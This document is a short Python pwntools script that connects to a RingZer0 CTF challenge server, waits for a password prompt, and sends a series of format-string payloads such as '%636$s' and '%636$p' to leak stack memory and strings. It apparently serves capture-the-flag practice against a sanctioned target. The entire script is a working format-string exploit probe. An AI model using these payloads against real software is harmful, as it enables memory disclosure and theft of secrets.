#!/usr/bin/env python3
from pwn import remote, context
import time

context.log_level = "error"
HOST = "challenges.ringzer0ctf.com"
PORT = 10109


def clean(b: bytes) -> str:
    return b.replace(b"\x00", b"").decode("latin1", "replace").replace("\r", "")


def run(payloads):
    r = remote(HOST, PORT, timeout=10)
    r.recvuntil(b"Password:", timeout=5)
    for p in payloads:
        marker = f"__PAYLOAD_{p.decode('latin1', 'replace')}__"
        r.sendline(p)
        time.sleep(0.15)
        out = r.recv(timeout=3)
        print("=== PAYLOAD", repr(p), "===")
        print(clean(out)[:1200])
    r.close()


if __name__ == "__main__":
    payloads = [
        b"@@%636$lx@@",
        b"@@%636$p@@",
        b"@@%636$s@@",
        b"@@%637$s@@",
        b"@@%638$s@@",
        b"@@%600$p.%610$p.%620$p.%630$p.%636$p.%640$p.%650$p@@",
        b"@@%600$s@@",
        b"@@%610$s@@",
        b"@@%620$s@@",
        b"@@%630$s@@",
        b"@@%640$s@@",
        b"@@%650$s@@",
    ]
    run(payloads)
